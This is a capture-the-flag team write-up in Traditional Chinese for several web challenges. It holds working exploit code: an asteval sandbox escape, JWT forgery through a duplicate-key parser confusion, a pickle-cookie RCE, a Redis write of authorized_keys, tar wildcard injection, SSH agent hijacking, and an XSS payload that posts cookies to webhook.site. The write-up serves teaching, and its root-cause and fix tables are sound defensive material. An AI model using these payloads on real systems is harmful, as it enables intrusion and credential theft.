**先用 `/api/packages/fetch` 的 SSRF 把後端 worker 的原始碼挖出來。** 這個 endpoint 只允許 `http://rules:8000/packages/` 前綴，但 client 端（aiohttp/yarl）會把明文 `..` 正規化，於是可以跳到 rules 的其他路由。`rule` 檔的回應 header 洩漏 `Link: </openapi.json>; rel="service-desc"`，照著讀 openapi 得到：

```
/control/verify (POST)      /control/issue-demo (GET)
/artifacts/bootstrap (GET)  /artifacts/static/{filename:path} (GET)
```

`bootstrap` 指出 worker 被打包成一個 wheel 放在 `releases/current/`。`/artifacts/static` 服務自 `public/` 且 `follow_symlinks=True`，再加一層 `..`（這次要用 `%2f`，因為 yarl 不解 `%2f`、但 rules 的 `{filename:path}` handler 會解）就能跳出去抓 wheel：

```
http://rules:8000/packages/../artifacts/static/..%2freleases%2fcurrent%2ftriangle_preload_core-2027.1.0-py3-none-any.whl
```

解開 wheel 拿到 `triangle_preload_core`（policy.py / rules.py / token.py / verifier.py），整個驗證邏輯攤開。METADATA 顯示用了 **asteval 1.0.5**、pysimdjson 8.0.0、orjson 3.13.0、Python 3.11。

#### 2. 找出漏洞

**漏洞一：JWT parser confusion（policy.py vs verifier.py 解同一份 header 卻用不同 JSON library）**

```python
# policy.py — 用 simdjson, 檢查白名單
proxy = simdjson.Parser().parse(header_bytes)
selected = {"alg": proxy["alg"], "kid": proxy["kid"]}          # pysimdjson: 重複 key 取「第一個」
if selected != {"alg": "RS256", "kid": "main.pem"}: reject

# verifier.py — 用 orjson 重新 parse 同一份 bytes, 且支援 HS256, 並用 kid 去讀金鑰檔
effective = orjson.loads(header_bytes)                          # orjson: 重複 key 取「最後一個」
algorithm, key_id = effective["alg"], effective["kid"]
key_path = (KEY_DIR / key_id).resolve()
if not key_path.is_relative_to(KEY_DIR.parent): reject          # 只擋「跳出 application root」
key = key_path.read_bytes()
if algorithm == "HS256":
    expected = hmac.digest(key, signing_input, sha256)         # 把檔案 bytes 當 HMAC secret
```

兩個 parser 對「重複 key」的取值策略相反（simdjson 取第一個、orjson 取最後一個），而 kid 的路徑檢查只擋跳出 root、沒擋「跳出 `keys/` 但仍在 root 內」。於是：header 放兩組 `alg`/`kid`，讓 policy 看到安全的 `RS256/main.pem`、verifier 看到 `HS256 + kid=../triangle_preload_core/token.py`。verifier 會把 `token.py` 這個**內容已知**的檔案 bytes 當 HMAC key——而我們手上就有這個檔，於是能自簽任意 claim（含 `scope: preload:preview`）。

**漏洞二：SSRF 前綴檢查 + 兩層路徑穿越（上面已用來挖 wheel，之後也用來任意讀檔）**

**漏洞三：asteval 1.0.5 沙箱逃逸。** `release/check` 在 capability 通過後，把我們的 `script` 丟進 asteval：

```python
evaluator = Interpreter(use_numpy=False)
for symbol in ("open", "load", "loadtxt", "genfromtxt"):
    evaluator.symtable.pop(symbol, None)
evaluator(script)                 # 外層另有自製 AST validator(RULE_INVALID), 阻擋大量構造
```

asteval 1.0.5 有公開漏洞（CVE-2025-24359 format-string、GHSA-vp47 AST 竄改）。題目用「停用 numpy + 自製 validator」想補掉，但沒補乾淨。

#### 3. 排除的做法

| 做法 | 結果 |
|:--|:--|
| JWT `alg:none` / 直接 HS256 用公鑰 confusion / kid 讀 /dev/null | 全回 `TOKEN_REJECTED`/`MALFORMED`，無 oracle；真正的洞是 simdjson vs orjson |
| SSRF 換 host（`a@b`、`a\@b`、`#`、十進位 IP）打 control | 最後都還是打到 rules；只有雙層 `..%2f` traversal 有效 |
| control 服務找 `issue-operator` / `/keys` / `/flag` 等端點 | 只有 `issue-demo`(發 guest) 和 `verify`(POST)，無法直接升權或拿旗 |
| SSRF 直接讀 flag（`/root/flag.txt`、`/proc/*/environ`） | rules 權限不足(500) 或虛擬檔 0 bytes；flag 在 triangle-snake 那台 |
| asteval：str.format / globals() / frame introspection / print 洩漏 Interpreter / genexpr.gi_frame | validator 全擋；且所有通往 builtins 的屬性都是 `__`-pattern |
| asteval：AST 竄改做 str subclass 改寫 startswith | asteval 1.0.5 無 `class`、無 `lambda`，做不出 subclass |

#### 4. 利用方式

**Stage 1 — 偽造 capability token**

1. SSRF 抓 wheel，取出 `triangle_preload_core/token.py` 的原始 bytes 當 HMAC key。
2. 組 header `{"alg":"RS256","kid":"main.pem","alg":"HS256","kid":"../triangle_preload_core/token.py"}`。
3. claims 設 `iss/aud` 照原值、`scope=["preload:read","preload:preview"]`、`exp` 未來。
4. HS256-簽名 → 送進 `release/check` 的 `Authorization: Bearer`，`CAPABILITY_REQUIRED` 消失，script 開始執行。

**Stage 3 — asteval 逃逸（核心）**

先用一連串最小 payload 測出 validator 的邊界（允許 def/listcomp/for/try/subscript/call/非 dunder 屬性/含 `__` 的字串字面值；封鎖所有 `__`-屬性、format/format_map、危險名稱、lambda/walrus/import/genexpr/yield/巢狀 f-string spec）。

突破點是 CVE-2025-24359 的一個變體：把 format spec 的大括號用 `\x7B`/`\x7D` 跳脫。

```python
def lender():
    ga
def pwn():
    try:
        f"{dict.mro()[1]:'\x7B__fstring__.__getattribute__.s\x7D'}"
    except Exception as ga:
        ga = ga.obj                                   # = object.__getattribute__
        sub = ga(dict.mro()[1], "__subclasses__")()   # object.__subclasses__()
        importer = None
        for i in sub:
            if "BuiltinImporter" in str(i):
                importer = i.load_module
        b = importer("builtins")
        return b.open("/run/secrets/flag").read()
pwn.body[0].handlers[0].name = lender.body[0].value   # GHSA-vp47: 竄改 AST 綁定 except 變數
result = pwn()
```

為什麼每一步都繞過了防線：

- `\x7B`/`\x7D` 讓 `{`/`}` 在 **AST 層**只是普通字元，format_spec 是一個 `Constant` 字串，不是巢狀 FormattedValue（躲過 validator 的「巢狀 spec」封鎖）；`__getattribute__` 也只存在於字串字面值裡，不是 AST 屬性節點（躲過 dunder 封鎖）。但到 **runtime**，asteval 內部的 `on_formattedvalue` 會做 `fmt.format(__fstring__=val)`，str.format 的 C 層欄位解析這時才對 `object.__getattribute__.s` 做真正的屬性存取（`.s` 不存在 → AttributeError，其 `.obj` = `object.__getattribute__`）。
- `dict.mro()[1]` = `object`：`mro` 是非 dunder 方法，asteval 和 validator 都放行，不碰任何 dunder 就拿到 `object`。
- 拿到 `object.__getattribute__` 後，`ga(object, "__subclasses__")()` 等於 `object.__subclasses__()`（字串參數躲過 dunder 檢查）；找 `BuiltinImporter.load_module`（非 dunder）載入 `builtins`，再 `open` 讀 flag。
- asteval 的 `except ... as ga` 無法正確把例外綁進 symtable（會 `NameError`）。借另一個函式 `lender`（body 就是裸名字 `ga`）的 `Name` 節點，竄改 `pwn` 的 except handler `.name`——這正是 GHSA-vp47「Procedure.body 是可讀寫的 AST，且 node_assign 對屬性寫入不過濾」。

**Stage 2（找 flag 位置）** 有了 RCE（uid 10001、cwd `/app`），`os.popen("find / -iname '*flag*'")` 找到 `/run/secrets/flag`，app 使用者讀得到。

> 整條鏈在本機裝 asteval 1.0.5 完整重現成功後才打 remote（見 `work/exp*` 的思路；`solve.py` 內嵌的 payload 本機讀 `/etc/hostname` 驗證 OK）。

#### 5. 偏移與數值的取得方式

- **HMAC key = `token.py` 的 bytes**：由還原的 `verifier.py` 得知 verifier 會 `read_bytes()` 該檔並當 HMAC secret；`solve.py` 每次執行都用 SSRF 重新抓 wheel 取出，保證與伺服器端 byte 一致（換 instance 也不會錯）。
- **traversal 深度 = 3**：用內容已知的 `/etc/passwd` 當探針，`..%2f` ×1、×2 回 404，×3 讀到 `root:...`，推得 `static_base`（`/srv/rules/public`）深度為 3；之後所有絕對路徑讀取沿用。
- **repeated-key 取值方向**：pysimdjson 取第一個、orjson/標準 json 取最後一個——查官方行為與實測（送 token 後 403→200）確認。
- **asteval 可用/被擋的構造**：全部由 `work/gta6_probe*.py`、`gta6_enum.py` 逐一實測（`RULE_INVALID`=422 擋 / `RULE_RUNTIME`=400 能跑 / 200 可用）得出，非憑記憶。
- **`/run/secrets/flag`**：RCE 後 `find / -iname '*flag*'` 找到，非猜測。

#### 6. 執行 script 取得 flag

```bash
python3 solve.py http://chals1.eof.ais3.org:<port>
```

`solve.py` 自成一體：SSRF 抓 wheel 取 HMAC key → 偽造 token → 送 asteval RCE payload → 印出 flag。

---

### 根本原因與修補

| 層 | 問題 | 修法 |
|:--|:--|:--|
| JWT | 同一份 header 用兩個對重複 key 行為不同的 parser（simdjson/orjson） | 解析一次、全程用同一份結果；拒絕重複 key |
| JWT | kid 路徑檢查只擋跳出 root | kid 當純檔名白名單（`kid in {"main.pem"}`） |
| JWT | 驗證端支援 HS256、而簽發端只用 RS256 | 驗證端寫死 `algorithms=["RS256"]` |
| SSRF | URL 只做前綴字串檢查、client 又會正規化 `..` | parse 後比對 host/path，並禁止 `..`／`%2f`；靜態服務關閉 `follow_symlinks` |
| 沙箱 | 語言層 AST validator 擋不住 runtime 的 str.format、可變的 Procedure.body | 升級 asteval ≥1.0.6；真正隔離放到 OS/進程層（seccomp / gVisor / WASM / 無網路子進程） |
---
## Chummy (web)
- Flag：`EOF{y0u_4r3_n07_fr13nd_0f_chummy_4nym0r3_380666423d7b0e22091c79e946f6124a}`
- 解題者：洪維濃(Vernon)
---
### 解題流程與思路
1. **觀察題目**
    - 一開始就可以看到提示並登入kevin.chen/iloveyou (ｃ開頭的姓氏隨便猜，會知道有沒有這個user存在)
    ![image](https://hackmd.io/_uploads/BJYPOTLbQl.png)
    - 觀察 URL：
    
    | 路徑 | 後端 | 特徵 |
    |:--|:--|:--|
    |`/sso/*`|	Go SSO Service|	登入/登出/驗證，發 session cookie（gorilla/securecookie）+ 自訂 `chummy_sso` token|
    |`/app/*`, `/api/v3/*`, `/static/*`	|Flask/Python|	主應用邏輯，kudos/partner wall 功能|
    
    response header 和 error page 格式不同 — /sso/ 回 Go 風格，/app/ 回 Flask/Jinja2 風格，可以判斷是兩個獨立服務。
    - API 版本差異
        瀏覽前端 JS 或攔截請求時，發現 API 有 v2 和 v3 兩個版本：
        -  `/api/v3/...` — 正常使用的，請求前端會帶 SSO cookie
        -  `/api/v2/...` — 前端沒在用，但還存在
        
        手動測試發現：
        ```bash
        # v3 — 沒帶 session cookie 會被 nginx auth_request 擋 -> 401
        curl "$HOST/api/v3/admin/welcome"

        # v2 只看 X-Chummy-User header，沒有身分驗證
        curl "$HOST/api/v2/admin/welcome" -H "X-Chummy-User: kevin.chen"
        ```
        nginx 對 v3 有 `auth_request` 保護
        
    - User 差異
    透過 v2 API 切換不同 `X-Chummy-User`，觀察到：
        - 一般用戶：只能看到 kudos wall、發送/接收表揚
        - admin：
            - 多出 welcome template 管理功能（`/api/v2/admin/welcome`）
            - 可以設定歡迎訊息的 template
            - 有 preview 功能（server-side render template -> 顯示結果）
            - Cookie 裡有 welcome_draft 保存草稿


    

3. **漏洞利用過程**
- Broken Access Control：發現 nginx 設定將 `/api/v3/*` 透過 `auth_request → /sso/verify` 保護，但 `/api/v2/*` **沒有走 SSO 驗證**，而是直接信任 `X-Chummy-User` header，因此可以直接 bypass 身分驗證。
    ```
    # 偽裝成 admin
    curl "$HOST/api/v2/admin/welcome" -H "X-Chummy-User: admin"
    ```
    拿到 admin 的 welcome template 管理介面。

- Jinja2 SSTI：`admin` 的 welcome template preview 有 Jinja2 `SandboxedEnvironment` SSTI，但有 keyword blocklist（擋 `format`、`__`、`os`、`globals`、`{0.` 等）+ runtime sandbox（擋 dunder attribute access）。
    測了多種方式，發現有以下方式可以繞過 sandbox：
    - 用 `|attr("\x66\x6f\x72\x6d\x61\x74")` hex 編碼繞 keyword blocklist
    - 用 `("{0" ~ "\x2epath")` string concatenation 繞 `{0.` pattern block
    - `str.format` 只能讀屬性（stringify），用來 leak `SECRET_KEY` 和 config
    ```
    # 讀取 config.SECRET_KEY
    payload = '{{ ("{"~"0.__class__"~"}")| attr("\\x66\\x6f\\x72\\x6d\\x61\\x74")(config) }}'
    ```
    取得以下資訊
    - `SECRET_KEY = a7b2d115da5ccfa126cbb2a9b4a6a73eaeae623c141970a04e15c8cd5cf54ec7`
    - `REDIS_URL = redis://ops:6379/0`
- Pickle Deserialization RCE：`app.py` 中 `welcome_draft` cookie 使用 `URLSafeSerializer(SECRET_KEY, salt="welcome-draft", serializer=pickle)` 反序列化 — 有了 SECRET_KEY 就能偽造 pickle payload。
    ```python
    from itsdangerous import URLSafeSerializer
    import pickle, os

    box = URLSafeSerializer(SECRET, salt="welcome-draft", serializer=pickle)

    class E:
        def __reduce__(self):
            return (os.system, ("setsid python3 /tmp/worker.py &",))

    cookie = box.dumps(E())
    # 帶上 Cookie: welcome_draft=<cookie> 打 /api/v2/admin/welcome
    ```
    RCE 在 web container 上以 www (uid 1000) 執行，無對外網路。
Exfil channel：寫入 Redis key welcome_template，透過 GET /api/v2/admin/welcome 讀回。
- Redis RDB 寫 SSH Key：發現 Redis (ops:6379) 允許 `CONFIG SET`（default user `nopass +@all`），可以用 RDB file-write 寫 `authorized_keys`。
    ```python
    import redis
    r = redis.from_url("redis://ops:6379/0")

    pub = "ssh-ed25519 AAAA... ctf"
    r.set("ak", "\n\n" + pub + "\n\n")
    r.config_set("dir", "/var/lib/redis/.ssh")
    r.config_set("dbfilename", "authorized_keys")
    r.save()
    ```
- SSH via curl libssh2：測試過 web container 沒有 ssh/paramiko，也無法 pip install（無外網），但有 curl 且編譯了 libssh2，支援 sftp:// 和 scp:// 。
    - 失敗紀錄：
        - 用 RSA key -> 被 OpenSSH 9.2 拒絕（ssh-rsa SHA-1 deprecation）
        - Ed25519 PKCS#8 PEM -> libssh2 Callback returned error
    - 解法：Ed25519 OpenSSH format -> 手動用 Python struct 組出 openssh-key-v1 格式
        ```python
        import struct, base64, os, redis

        def ssh_string(v):
            return struct.pack(">I", len(v)) + v

        # --- 產生 ed25519 keypair 並轉 OpenSSH format ---
        subprocess.run(["openssl", "genpkey", "-algorithm", "ED25519", "-out", "/tmp/ed.pem"], check=True)
        subprocess.run(["openssl", "pkey", "-in", "/tmp/ed.pem", "-outform", "DER", "-out", "/tmp/ed.der"], check=True)
        subprocess.run(["openssl", "pkey", "-in", "/tmp/ed.pem", "-pubout", "-outform", "DER", "-out", "/tmp/edpub.der"], check=True)

        seed = open("/tmp/ed.der", "rb").read()[-32:]
        public = open("/tmp/edpub.der", "rb").read()[-32:]

        key_type = b"ssh-ed25519"
        public_blob = ssh_string(key_type) + ssh_string(public)
        chk = int.from_bytes(os.urandom(4), "big")
        pb = (struct.pack(">II", chk, chk)
              + ssh_string(key_type) + ssh_string(public)
              + ssh_string(seed + public) + ssh_string(b"ctf"))
        pad = 8 - (len(pb) % 8)
        if pad == 8: pad = 0
        pb += bytes(range(1, pad + 1))

        blob = (b"openssh-key-v1\x00"
                + ssh_string(b"none") + ssh_string(b"none") + ssh_string(b"")
                + struct.pack(">I", 1) + ssh_string(public_blob) + ssh_string(pb))

        enc = base64.b64encode(blob).decode()
        with open("/tmp/ed", "w") as f:
            f.write("-----BEGIN OPENSSH PRIVATE KEY-----\n"
                    + "\n".join(enc[i:i+70] for i in range(0, len(enc), 70))
                    + "\n-----END OPENSSH PRIVATE KEY-----\n")
        os.chmod("/tmp/ed", 0o600)

        pub = "ssh-ed25519 " + base64.b64encode(public_blob).decode() + " ctf"
        with open("/tmp/ed.pub", "w") as f:
            f.write(pub + "\n")

        # --- Redis RDB write authorized_keys ---
        r = redis.from_url("redis://ops:6379/0")
        r.set("ak", "\n\n" + pub + "\n\n")
        r.config_set("dir", "/var/lib/redis/.ssh")
        r.config_set("dbfilename", "authorized_keys")
        r.save()
        # 還原
        r.config_set("dbfilename", "dump.rdb")
        r.config_set("dir", "/var/lib/redis")
        ```
    用 curl sftp 存取 ops：
    ```bash
    curl --key /tmp/ed --pubkey /tmp/ed.pub -u redis: sftp://ops/path/to/file
    ```
- Tar Checkpoint Injection（提權到 ops-admin）：發現 ops 上有 cron 每分鐘以 `ops-admin` 執行
    ```bash
    cd /srv/handoff && tar czf /var/backups/handoff/handoff.tgz *
    ```
    `/srv/handoff/` 權限 `drwxrws--- root:ops`，redis 在 `ops` group 裡可以寫入。
    - Tar wildcard expansion 注入：
    ```bash
    # 上傳三個檔案
    sftp upload: zz_run.sh           # 要執行的腳本
    sftp upload: --checkpoint=1
    sftp upload: --checkpoint-action=exec=sh zz_run.sh
    ```
    Tar 展開 * 時把檔名當參數，觸發 `--checkpoint-action=exec=sh zz_run.sh`，以 `ops-admin` 身份執行任意命令。
- SSH Agent Forwarding Hijack：ops-admin 有 healthcheck 定時 SSH 到 vault，且 `AllowAgentForwarding yes`。Agent socket 在 `/tmp/ssh-*/agent.*`。
    ```bash
    # 在 ops-admin 的 job 中搜尋 agent socket
    for envfile in /proc/[0-9]*/environ; do
        [ -r "$envfile" ] || continue
        s=$(tr '\000' '\n' < "$envfile" | sed -n 's/^SSH_AUTH_SOCK=//p')
        [ -n "$s" ] && [ -S "$s" ] || continue
        if SSH_AUTH_SOCK="$s" ssh-add -l >/dev/null 2>&1; then
            export SSH_AUTH_SOCK="$s"
            break
        fi
    done
    # 現在可以用 ops-admin 的 agent 身份 SSH 到 vault
    # ssh admin@vault ...
    ```
- Path Traversal in vault-health：vault 上的 forced command `/usr/local/bin/vault-health` 有 `log` 子命令：
    ```bash
    # /usr/local/bin/vault-health
    case "${argv[0]:-status}" in
      log) tail -n 50 "/var/log/vault/${argv[1]:-cron.log}" ;;
    esac
    ```
    `argv[1]` 在雙引號內（無 command injection），但可以 path traversal：
    ```bash
    ssh admin@vault log ../../../etc/passwd     # 讀任意檔案
    ssh admin@vault log ../../../root/flag      # Permission denied (admin uid 1000)
    ```
- 讀 vbackup 私鑰 (0644 權限洩漏)：透過 path traversal 讀 `/var/log/vault/cron.log`
    - 發現：
        - `vbackup` 每天 03:00 跑 `backup-sync`，SSH 到 `redis@ops`
        - 自 12/14 起失敗：`UNPROTECTED PRIVATE KEY FILE! Permissions 0644`
    
    代表 `/home/vbackup/.ssh/id_ed25519` 權限是 `0644` -> 所有人都可讀
    ```bash
    ssh admin@vault log ../../../home/vbackup/.ssh/id_ed25519
    # 完整的 ed25519 私鑰
    ```
    透過 path traversal 直接讀取 `authorized_keys`：
    ```bash
    ssh admin@vault log ../../../home/vbackup/.ssh/authorized_keys
    # → ssh-ed25519 AAAA... vbackup@vault  <- 無 command= 限制
    ```
- SSH as vbackup ( 讀 flag )：`admin-keys` script 只處理 user `admin` ，其他 `exit 0` 後 fallback 到 `AuthorizedKeysFile`。vbackup 的 authorized_keys 沒有 forced command `command=` -> full shell。
    ```bash
    # 在 ops 上，用從 vault 讀到的 vbackup key
    ssh -i /tmp/vb_key vbackup@vault
    # uid=1001(vbackup) <- full shell
    ```
    Flag 位置：
    ```
    -rw-r----- 1 root vbackup 75 ... /home/vbackup/flag_05bf105e-...txt
    ```
    Owner root、group vbackup、權限 `rw-r-----` -> vbackup 可讀
    ```
    cat /home/vbackup/flag_05bf105e-0979-473a-a2ce-fd6a915ba773.txt
    # → EOF{...}
    ```
3. **script 執行結果(拿flag)**
    ![image](https://hackmd.io/_uploads/r165YyDWQl.png)

    

---

## Server-Side Rendering（web）

- Flag：`EOF{n07_my_bu9_45k_7h3_b4ck3nd_228f4d6516ee58f1d240645f4a7f296c}`
- 解題者：謝瑋諺(Allen)

### 解題流程與思路

1. **觀察題目**

   題目沒有附件，只給 instancer `http://chals1.eof.ais3.org:30200`，輸入 CTFd token 後會開一個實例（例如 `http://chals1.eof.ais3.org:30243/`）。題目敘述：「我是前端工程師。資安部門說源碼掃描掃到 XSS。我們開會討論了一下：前端有漏洞，那把前端變成後端就沒問題了吧？」

   實例的 HTML 只有一個 `<canvas id="screen">`、一個隱藏的 `<textarea id="ime">` 和 `/__rbi/client.js`。這是 **RBI（Remote Browser Isolation）**：伺服器上的 headless Chrome 開 `http://board:3000`（Rails 寫的便利貼站「Stickies」），把畫面用 JPEG 串流到 canvas。使用者的滑鼠和鍵盤則透過 WebSocket 傳回去。

   從 `client.js` 還原出的 WebSocket 協定（第一個 byte 是類型）：

   ```
   client → server
     1 move(x,y)        2 down(x,y,btn,clicks)   3 up(...)        4 wheel
     5 keydown(key)     6 keyup(key)             7 insertText     9 navigate(path)
     10 resize(w,h)     11 frame ack
     8  ← client.js 定義了但沒有使用
   server → client
     129 全畫面 JPEG    131 tiles    130 JSON {url, path, title, dialog, ...}
   ```

   站上的功能：「便利貼牆」`/`、「新增便利貼」`/new`（輸入框標示「支援 HTML 與自訂樣式」）、「全部撕掉」。直接開 `/flag` 會看到：

   ```
   403 Forbidden: this endpoint is an internal API for this site's scripts.
   ```

2. **找出漏洞**

   便利貼可以放 `<style>`，所以先用 CSS 把伺服器頁面裡的 `head`、`script`、`meta` 設成 `display:block`，直接從畫面讀到牆頁的原始碼：

   ```js
   // 便利貼內容由 /notes 載入
   document.addEventListener("DOMContentLoaded", async () => {
     const board = document.getElementById("board");
     const token = document.querySelector('meta[name="csrf-token"]').content;
     const res = await fetch("/notes", { headers: { "X-CSRF-Token": token } });
     board.replaceChildren(document.createRange().createContextualFragment(await res.text()));

     const s = document.createElement("script");
     s.nonce = document.getElementById("csp-nonce").value;
     s.src = "/relative-time.js";
     document.head.append(s);
   });
   ```

   - `createContextualFragment` 插入的 `<script>` **會被執行**，這就是源碼掃描抓到的 XSS。但頁面有 nonce 型 CSP，沒有正確 nonce 的 script 都會被擋。
   - nonce 放在 `<input type="hidden" id="csp-nonce" value="...">`。`value` 是一般屬性，**CSS 屬性選擇器讀得到**（不像 `nonce` 屬性會被瀏覽器隱藏）。
   - 每次正常載入 nonce 都不一樣，所以「這次洩漏、下次再用」行不通。洩漏和使用必須發生在同一份文件上。
   - RBI 的 **類型 8 封包是伺服器端瀏覽器的「上一頁」**。Chrome 做 back/forward 時會直接用 HTTP 快取裡的 HTML（不重新驗證），**nonce 不變**。但便利貼是 `fetch("/notes")` 動態抓的，**每次都是最新內容**。

   三者合起來：只要一直回到同一份被快取的牆頁，就能一輪一輪地用新的 CSS 洩漏同一個 nonce，最後再貼上帶這個 nonce 的 `<script>`。

3. **排除的做法**

   | 做法 | 結果 |
   |:--|:--|
   | `<img src=x onerror=...>`、沒有 nonce 的 inline `<script>`、`data:` script | 被 CSP 擋下，也沒有 `strict-dynamic` |
   | 注入 `<base href>` 劫持 `/relative-time.js` | relative-time 仍從原站載入，推測 CSP 有 `base-uri` |
   | 注入 `<input id="csp-nonce">` 做 DOM clobbering | 真正的 `#csp-nonce` 在 `#board` 之前，`getElementById` 拿到的還是它 |
   | 用 iframe / object / embed 讀 `/flag`、`/notes` | 一樣 403，一定要站內 script 帶 header fetch |
   | 導航到外部 URL、`view-source:`、`127.0.0.1:9222`（DevTools） | navigate 封包只接受 board 的路徑；點連結出去都是 `chrome-error://chromewebdata/` |
   | 洩漏 nonce 後，下次載入再用 | 每次 goto 載入 nonce 都不同（第一個字元三次分別是 `1`、`h`、`Y`） |
   | 滑鼠 back 鍵（button 3）、`Alt+ArrowLeft`、`BrowserBack`、client 端 `history.back()` | 伺服器都是重新 goto，nonce 會換 |

4. **利用方式**

   1. **建立被快取的牆頁**：用 navigate 封包載入 `/` 一次，這份 HTML 的 nonce 記為 N。之後每一輪最後都用類型 8 回到這一頁。
   2. **逐字洩漏 nonce**：每一輪到 `/new` 按「全部撕掉」，再貼一則只有 CSS 的便利貼。`CS` 是候選字元集 `A–Z a–z 0–9 + / = - _`，共 66 個：

      ```css
      body::before{content:"";position:fixed;top:300px;left:-500px;
                   width:24px;height:24px;background:#000;z-index:2147483647}
      body:has(#csp-nonce[value^="<已知前綴>A"])::before{left:0px}
      body:has(#csp-nonce[value^="<已知前綴>B"])::before{left:24px}
      ...（CS 裡每個字元一條）
      ```

      接著送類型 8 往回走，直到 path 回到 `/`。這時 HTML 來自快取，nonce 還是 N；`/notes` 重新抓到這則 CSS，命中的那條規則把黑色方塊移到第 i 格。
   3. **讀結果**：canvas 是伺服器畫面的 JPEG，直接在自己的瀏覽器用 `getImageData` 讀 `(i*24+12, 312)` 的像素。剛好一格是黑的，就得到下一個字元。
      - 用 `body::before` 而不是便利貼裡的元素，是因為便利貼有 `transform`，裡面的 `position:fixed` 會以便利貼為基準，位置不固定。
   4. 重複 24 輪，第 25 輪沒有任何一格命中，代表結束。nonce 是 24 字元的 standard base64（結尾 `==`）。
   5. **執行 JS**：貼上這則便利貼，再往回走到 `/`：

      ```html
      <script nonce="N">(async()=>{
        const t=document.querySelector('meta[name=csrf-token]').content;
        const r=await fetch('/flag',{headers:{'X-CSRF-Token':t}});
        document.body.textContent=r.status+' '+await r.text();
      })()</script>
      ```

      `createContextualFragment` 插入時 nonce 符合，script 執行，用站內身分帶 `X-CSRF-Token` 去 fetch `/flag`，回應 `200 {"flag":"EOF{...}"}` 直接顯示在 RBI 畫面上。

5. **偏移與數值的取得方式**

   - WebSocket 封包格式（類型編號、x/y 是 little-endian uint16、key 封包是 `[type, len, utf8...]`）：讀 `/__rbi/client.js`（minified，還原 `t={t:1,o:2,i:3,u:4,l:5,m:6,p:7,$:8,h:9,A:10,T:11}` 這個對照表）。
   - 類型 8 = history back：實測從 `/new` 送 `[8]` 回到 `/`。在同一份牆頁上連續三次洩漏第一個字元都是 `8`，而正常 goto 載入三次得到 `1`、`h`、`Y`。
   - 回到上一頁時 `/notes` 會重新 fetch：先清空便利貼再往回走，牆上的舊便利貼消失，新的 CSS 規則也生效（第二輪洩漏出第二個字元）。
   - 牆頁原始碼與 `#csp-nonce`：CSS `head,script,meta{display:block}` 加上 `script::before{content:attr(src)}`、`meta::before{content:attr(name) attr(content)}` 畫在畫面上讀到。
   - `/new` 上的點擊座標（遠端 viewport 2040×939）：輸入框 `(341,176)`、「貼上」`(709,152)`、「全部撕掉」`(78,302)`。由截圖座標乘上 canvas 寬度與截圖寬度的比例（2040/1568）換算，再實際點擊確認。
   - 長文字要切成每段 300 字元用類型 7 送；一次送太長，伺服器端會掉字。
   - `/flag` 需要的 header：只帶 `X-CSRF-Token` 就回 200（另一組同時帶 `X-Requested-With` 也是 200）。

6. **執行 script 取得 flag**

   這個 exploit 必須透過 RBI 的 WebSocket 操作，並從 canvas 讀像素，所以寫成瀏覽器腳本：用 Chrome 開題目實例，等畫面出現後，在 DevTools Console 貼上 `solve.js` 整份執行。約 8～10 分鐘後，畫面上會顯示 `/flag` 的回應。

   完整 script：`solve.js`（附在同一資料夾）

---
## Vincent55（web）
- Flag：未成功解出
- 解題者：呂安曦

### 解題流程與思路
1. **觀察題目網頁**
    題目描述是一個 Vincent55 的 blog，進入後首頁是一個以 Hugo 產生的個人 blog，包含 about、posts、tags，和很多文章。其中幾篇文章頁面除了文章內容之外，還有載入留言功能：
2. **嘗試新增留言**
    使用 `POST /comments` 新增留言、`GET /comments?post=...` 取得指定文章的留言 HTML
    - `message`：留言內容 
    - `post`：指定留言所屬文章。 
    - `className` ：指定留言 template 的 .NET 類別
    
    前端 `comments.js` 會把留言回應直接指定給 `comment-list.innerHTML`，並提供 Plain、Note、Quote 三種 template
    發現留言內容可能造成 HTML/JavaScript injection，`className` 也可能被用來控制伺服器端建立的型別
3. **留言功能 & Stored XSS**
    文章頁面載入POST 欄位為 `message`、`className` 和 `post`。預設型別是：
    
   ```text
   Guestbook.Templates.PlainTemplate
   Guestbook.Templates.NoteTemplate
   Guestbook.Templates.QuoteTemplate
   ```
   `className` 由前端直接送出，伺服器沒有限制它在這三個值內
   
   留言內容沒有 HTML escaping。
   - `<b>probe</b>` 會以 HTML 顯示
   
   `<script>` 透過 `innerHTML` 插入後不會執行，但 event handler 可以執行：

   ```html
   <img src=x onerror="fetch('https://webhook.site/<token>',{method:'POST',mode:'no-cors',body:document.cookie})">
   ```
    webhook 能收到自己的 in-app browser 觸發的 request，但沒有找到能讓目標 bot 載入留言的入口，不能確認管理員或機器人會瀏覽留言
4. **建立`className` 任意型別**

   用不存在的型別測試：

   ```bash
   curl -X POST 'http://chals3.eof.ais3.org:<INSTANCE_PORT>/comments' \
     --data-urlencode 'message=x' \
     --data-urlencode 'className=Nope' \
     --data-urlencode 'post=/posts/python-without-parentheses/'
   ```

   報錯：

   ```text
   Could not load type 'Nope' from assembly 'Guestbook, Version=0.0.0.0 ...'
   ```

   從 stack trace 和結果推測 server-side 的程式類似：

   ```csharp
   var type = Type.GetType(className, true);
   var obj = Activator.CreateInstance(type, new object[] { message });
   var output = obj.ToString();
   ```
    測試結果：

   | `className` | 結果 |
   |:--|:--|
   | `System.String, mscorlib` | NullReferenceException |
   | `System.IO.FileInfo, mscorlib` | 留言顯示輸入的路徑 |
   | `System.Text.StringBuilder, mscorlib` | 留言顯示輸入文字 |
   | `System.IO.StreamReader, mscorlib` | 成功開啟檔案，但留言只顯示 `System.IO.StreamReader` |
   | `System.Net.WebClient, System` | assembly 無法載入
   
   `StreamReader` 報錯：

   ```text
   System.IO.StreamReader..ctor(String path)
   Guestbook.CommentsHandler.ProcessRequest(HttpContext context)
   ```
    -> `message` 會被當成檔案路徑傳給 `StreamReader`，會存取 UNC 路徑
    -> 考慮用 VPS 接收 SMB callback

4. **VPS 的網路與環境嘗試**

   一開始考慮：

   ```bash
   cloudflared tunnel --url http://localhost:8000
   ```

   但 Cloudflare Tunnel 只適合 HTTP/HTTPS，沒有直接提供 TCP/445 SMB
   -> 改用 Ubuntu VPS 並開放 TCP/445。

   使用 Responder：

   ```bash
   sudo tcpdump -ni any tcp port 445
   sudo systemctl stop smbd nmbd
   sudo .venv/bin/python Responder.py -I ens5 -dwv
   ```

   tcpdump 可看到目標 `35.201.157.81` 連線，但當時 VPS 回 TCP RST：

   ```text
   In  IP 35.201.157.81.* > 172.31.40.157.445: Flags [S]
   Out IP 172.31.40.157.445 > 35.201.157.81.*: Flags [R.]
   ```
   Responder 顯示 SMB server ON，但沒有 NTLM event。
